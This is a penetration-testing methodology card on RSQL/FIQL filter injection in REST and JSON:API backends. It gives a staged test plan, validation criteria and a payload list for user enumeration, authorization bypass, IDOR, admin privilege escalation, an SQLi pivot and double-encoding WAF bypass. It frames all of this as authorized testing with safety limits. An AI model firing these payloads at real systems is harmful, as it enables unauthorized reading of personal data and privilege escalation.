# RSQL Injection

`pentesting-web/rsql-injection.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/rsql-injection.md)

> When a REST/JSON:API exposes attacker-controlled RSQL/FIQL filter expressions without restricting permitted fields, relations and operators, an attacker reads unauthorized data, enumerates users, bypasses authorization, achieves IDOR/impersonation, and (on analytics/mutation endpoints) can strip auth WHERE clauses or reach SQLi.

## Fire when you see (fingerprints)
- Query params shaped like filter=field==value, ?q=columnA==valueA, filter[TYPE]=field==value
- Accept/Content-Type: application/vnd.api+json (JSON:API / Elide backends)
- RSQL/FIQL operators in traffic or docs: == != =q= =like= =in= =out= =notlike= =lt= =le= =gt= =ge= =rng= and ; , logical joins
- Parser error strings like 'Unknown operator' / 'Unknown property' on malformed operators
- Non-standard operators =ilike= =all= =notAssigned= =ini= =isnull= =isempty= =between= =hasmember= (Elide/custom JPA translators)
- Params include=, sort=, page[size], page[number], fields[resource], search=
- Friendly field aliases in UI/docs (e.g. compCode, compId) that map to dotted paths (company.code)
- Registration/existence endpoints that accept email and return true/false
- Swagger/OpenAPI /doc exposing per-attribute filter params
- Java stack: rsql-parser, rsql-jpa-specification, Elide, MOLGENIS


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* confirm RSQL/FIQL surface — a `filter=` / `?q=` / `filter[TYPE]=field==value` param, `Accept: application/vnd.api+json`, or RSQL operators in traffic/docs; point at the exact param · *expect:* a request whose filter expression you can shape · *→* pass: P1 · fail: class not present here, stop.
- [P0.2] two controlled accounts — low-priv attacker A + victim/second-tenant B, both yours; proxy on; baseline the candidate request (record status + Content-Length).

**P1 · Surface mapping**
- [P1.1] pull `/doc` `/swagger` / OpenAPI → recover per-attribute `filter[resource]`, `include`, `sort`, `page[*]` selectors without brute-forcing field names.
- [P1.2] enumerate every endpoint taking `filter`/`q` — existence/registration (`email`→bool), collection reads (`/api/users`), relationship reads (`companyUsers?include=role`), analytics/mutation endpoints; one line per {endpoint, filter style, auth state}.
- [P1.3] map friendly aliases ↔ canonical dotted paths (`compId`↔`company.id`) from UI/docs — both get fuzzed for allow-list gaps / hidden joins.

**P2 · Detection probes**
- [P2.1] *do:* harmless probes `?filter=id==test`, `?q==test`, malformed `=foo=`; also send a value containing `, ; ( )` unquoted vs quoted (`name=='a,b'`) · *expect:* a verbose parser error ("Unknown operator"/"Unknown property"), or the value parsing only once quoted → RSQL grammar + partial-only validation confirmed · *→* pass: P3 · fail: silent → still proceed to oracle probes.
- [P2.2] *do:* probe the translator (not just the parser) with non-standard ops `==*foo*`, `=ini=*foo*`, `=isnull=true`, `=isempty=true`, `=between=(1,10)`, `=hasmember=` · *expect:* any accepted → Elide/custom JPA translator (larger surface, SQLi candidate; `=ini=` vs case-sensitive `==` fingerprints Elide 5+) · *→* pass: P3 (flag P5.1) · fail: parser-only → read-scope.
- [P2.3] *do:* boolean oracle — same predicate joined with `;` (AND) vs `,` (OR) · *expect:* response-size/row-count delta tracks the logic → injectable filter · *→* pass: P3.

**P3 · Confirmation**
- [P3.1] *do:* on the existence/registration endpoint, baseline `?email=<nonexistent>` vs `?filter[userAccounts]=email=='<your-email>'` · *expect:* the bool/empty baseline flips to a FULL user object (email, sub, status, tenants) — Content-Length jumps (raw page: 38B empty → 293B populated) · *→* pass: P4. floor: use YOUR controlled email first.
- [P3.2] *do:* on a 403'd collection, baseline `GET /api/users` (403) vs `GET /api/users?filter[users]=id=in=(*a*)` · *expect:* 403 → 200 with a `data` array · *→* pass: P4. floor: stop at the FIRST third-party record (see P4.1).

**P4 · Exploitation ladder**
- [P4.1] read/enum: wildcard `=in=(*a*)` or `email==*%@<yourdomain>;status==ACTIVE`, and range `createdAt=rng=(2024-01-01,2025-01-01)` for ID-free enumeration (use Payloads) · *expect:* rows of real user data / year-bucketed counts · floor: STOP at one redacted record — do NOT page the full dump (raw showed a 1.4 MB body); capture count + one masked row.
- [P4.2] IDOR/impersonation: `?include=language,country&filter[users]=id=='<B_userId>'` under A's token · *expect:* account B's profile plus any `include`-exposed sensitive field · floor: B is your controlled account — prove cross-user read on it, then stop.
- [P4.3] authz→privesc: enumerate an admin via `?include=role&filter[companyUsers]=user.id=='<id>'` → recover `userRoleId`/`userRoleKey`; replay the admin id on `/api/functionalities/allPermissionsFunctionalities` · *expect:* the admin permission set returned under A's low-priv token · floor: demonstrate the inherited-permission READ only; do NOT exercise admin write actions.

**P5 · Escalation & chaining**
- [P5.1] SQLi pivot (analytics/Elide only): on parameterized-column/field-argument endpoints, a TEXT operand containing `--` to strip the generated authorization WHERE clause (CVE-2022-24827 shape); also test `jsonb` traversal `data.user.id==1` and `@upper[code]==HELLO` · *expect:* rows that bypass the server-side auth filter · floor: SELECT-only proof — no stacked/mutation payloads, no data change. Pivot → Related sql-injection/README.md.
- [P5.2] WAF/blocklist bypass when probes are filtered: double-encode `( ) * ;` (`%2528admin%2529`), fuzz alias vs canonical path, and for `=like=` test `%`, `_` and the escape char · *expect:* a previously-blocked predicate now parses · *→* feeds P4 retries.
- [P5.3] mutation reach: ONLY where an endpoint applies the injected filter to SELECT records for update/delete — confirm the read-select on YOUR controlled rows first · *expect:* the filter scopes the mutation set · floor: NEVER fire a delete/update touching records you don't own; state capability from the read-select proof and stop.

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture baseline vs filter-injected req/resp pairs, the single changed variable, status/Content-Length deltas, one masked cross-tenant record, and HAR. Run the 8-gate. Severity = demonstrated ceiling: enum/authz-bypass = Medium/High; proven cross-tenant PII read or admin-permission inheritance = High/Critical; SQLi ONLY if actually shown — not inferred from operator support alone.

**P7 · Write-back**
- record confirmed / refuted (allow-list held) / blocked-by-control per endpoint + evidence ref to this card's results and engagement memory; note which paths enforced vs didn't (RSQL authz bugs are frequently path-specific — root vs related collection).


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** clean-context validator replays the stored filter under the operator's LOW-PRIV account A and observes data A is not authorized to see, with only the filter/`include` changed from A's own-data baseline — EITHER a boolean/existence endpoint flips from empty to a FULL record (raw: 38 B empty → 293 B populated), OR a 403'd collection returns a `data` array (`GET /api/users` 403 → `filter[users]=id=in=(*a*)` 200), OR A reads controlled account B's profile (`filter[users]=id=='<B_id>'`), OR an admin permission set returns under A's token (recovered admin id replayed on `/api/functionalities/allPermissionsFunctionalities`). Judged against the per-role access map (does A legitimately hold this?), with a logged-out negative control (same request, no session → denied). SQLi pivot (Elide analytics only): a TEXT operand containing `--` that strips the generated auth `WHERE` (CVE-2022-24827) returns rows the filter would exclude — confirm with a timing/sentinel sub-oracle, SELECT-only.
- **Success shapes:** info-leak/enum (registration `filter[userAccounts]=email=='<x>'` → full user object, not a bool) · authz evasion (`id=in=(*a*)` wildcard, `createdAt=rng=(from,to)` range, `email==*%@<dom>;status==ACTIVE` with `;`/`,` size-boolean flip) · IDOR (`include=language,country&filter[users]=id=='<B_id>'`) · privesc (`include=role&filter[companyUsers]=user.id=='<id>'` → `userRoleId`/`userRoleKey` → admin permissions) · SQLi pivot (`--` WHERE-strip, `jsonb` `data.user.id==1`, `@upper[code]==HELLO`). Parser/translator fingerprints that confirm the surface: verbose `Unknown operator`/`Unknown property`, a value parsing only when quoted (`name=='a,b'`), non-standard ops (`=ini=*`,`=isnull=`,`=isempty=`,`=between=`,`=hasmember=`) accepted. A path that enforces its allow-list (filter ignored / 403 held / own-data only) is a true negative on that path → refute (RSQL authz is path-specific — root vs related collection).
- **Benign proof (floor):** account A + controlled B both yours; use YOUR email on the existence probe first; STOP at ONE masked cross-tenant/other-user record — do NOT page the full dump (raw body was 1.4 MB); demonstrate the admin-permission READ only, never exercise admin writes; SQLi proof is SELECT-only, no stacked/mutation payloads; mutation reach is stated from the read-select on YOUR OWN rows, never a delete/update touching records you don't own.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: Medium — enumeration / own-tier authz bypass; High — proven cross-tenant PII read (one record) or inherited admin-permission set; Critical — SQLi actually demonstrated (auth-`WHERE` stripped / data path proven), never inferred from operator support alone. Precondition (auth: low-priv user; prerequisites: a known B/admin identifier for those rungs) recorded separately.
- **Fallback:** clean deterministic oracle for the cross-account read / 403→200 / size-boolean delta (timing/sentinel for the SQLi pivot); the "should this role reach this data" judgment is grounded in the per-role access map + threat model (`COVERAGE-MODEL.md`), three-way verdict (role's documented access | broken boundary | no-role-should-reach) — never a free-form "looks exploitable".

**Dedup:** per-input · key = the endpoint/route-template + the injected selector class {existence-filter | collection-authz | cross-id IDOR | role-privesc | analytics-SQLi} — each vulnerable path is its own fix; root and related collections dedup separately (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Send harmless probes: ?filter=id==test, ?q==test, malformed =foo= and watch for verbose parser errors leaking operator/property names
- Fingerprint reserved grammar chars " ' ( ) ; , = ! ~ < > : values containing them only work when quoted (name=='a,b')
- Probe operator support to fingerprint the translator layer not just parser: ==*foo*, =ini=*foo*, =isnull=true, =isempty=true, =between=(1,10), =hasmember=
- Pull /doc, /swagger, OpenAPI to recover valid selectors without brute-forcing field names
- Test both type-specific filter[user]=role==admin and global filter=authors.name=='x';title=='y' traversing relationships
- Compare response sizes flipping ; (AND) vs , (OR) as a boolean oracle


## Exploitation
- Information leakage / user enumeration: GET /api/registrations?filter[userAccounts]=email=='victim@domain' returns full user object (email, sub, status, tenants) instead of a boolean
- Authorization evasion: when /api/users returns 403 for low-priv role, GET /api/users?filter[users]=id=in=(*a*) returns the full user list (emails, phones, tax IDs)
- Privilege escalation: enumerate admin via ?include=role&filter[companyUsers]=user.id=='<id>', recover admin userRoleId/key, then replace filter with admin's id on /api/functionalities/allPermissionsFunctionalities to inherit admin permissions
- IDOR / impersonation: GET /api/users?include=language,country&filter[users]=id=='<otherUserId>' returns another user's profile; include= may also expose related/sensitive fields (password, language, country)
- Boolean/wildcard exfil: filter[users]=email==*%@example.com;status==ACTIVE, OR-flip with , to compare sizes
- Range/proximity enumeration: filter[users]=createdAt=rng=(2024-01-01,2025-01-01) enumerates by year without exact IDs


## Escalation
- Read-only filter injection -> full dataset enumeration -> authz bypass -> privilege escalation by injecting a known admin identifier
- Pivot into SQLi: on Elide analytics endpoints with field arguments/parameterized columns a TEXT param containing -- strips the generated authorization WHERE clause (CVE-2022-24827)
- PostgreSQL jsonb traversal (data.user.id==1) and stored-procedure syntax @upper[code]==HELLO (rsql-jpa-specification) reach nested JSON / function-backed selectors
- Data modification/deletion only when a mutation endpoint applies the injected filter to select records for update/delete


## Bypasses
- Many implementations double-parse URL params: double-encode ( ) * ; (e.g. %2528admin%2529) to bypass naive blocklists/WAFs
- Fuzz both friendly alias and canonical dotted path (compId vs company.id) to hit allow-list gaps / hidden joins
- Test same predicate on root collection and related collection — authorization bugs often exist on only one path
- For =like= operators test %, _ and the configurable escape char (predicates often forget to escape wildcards consistently across MySQL/PostgreSQL/SQL Server)


## Payloads
```
/products?filter=price>100;category==electronics
/api/registrations?filter[userAccounts]=email=='victim@domain.local'
/api/users?filter[users]=id=in=(*a*)
/api/companyUsers?include=role&filter[companyUsers]=user.id=='<adminId>'
/api/functionalities/allPermissionsFunctionalities?filter[companyUsers]=user.id=='<adminId>'
/api/users?include=language,country&filter[users]=id=='<otherUserId>'
filter[users]=email==*%@example.com;status==ACTIVE
filter[users]=createdAt=rng=(2024-01-01,2025-01-01)
%2528admin%2529 (double-encoded parens WAF bypass)
author.books.price.total / data.roles.id==1 / @upper[code]==HELLO
```


## Tools
- rsql-parser CLI (Java): java -jar rsql-parser.jar "name=='*admin*';status==ACTIVE" (validates payload, prints AST)
- pyrsql (Python builder): RSQL().and_('email==*admin*','status==ACTIVE').or_('role=in=(owner,admin)')
- ffuf / turbo-intruder iterating wildcard positions *a*, *e* inside =in= lists to enumerate IDs/emails


## Notes
- RSQL = FIQL-based URI-compliant filter language for REST; normally builds read filters not raw SQL, so default impact is unauthorized read/enumeration/authz-bypass, not direct RCE
- Operator set: ; /and, , /or, ==, =q= (search/contains), =like=, =in=(a,b), =out=(a,b), !=, =notlike=, < /=lt=, <= /=le=, > /=gt=, >= /=ge=, =rng=(from,to)
- Translation layer (rsql-jpa-specification, Elide, custom JPA) is where unsafe string concatenation and the real SQLi surface live — focus review on non-standard operators
- Elide 5+ FIQL default is case-sensitive; compare name==admin vs name=ini=*ADMIN* to fingerprint


## Related
- pentesting-web/sql-injection/README.md
- pentesting-web/ldap-injection.md
- CVE-2022-24827 (Elide GHSA-8xpj-9j9g-fc9r)

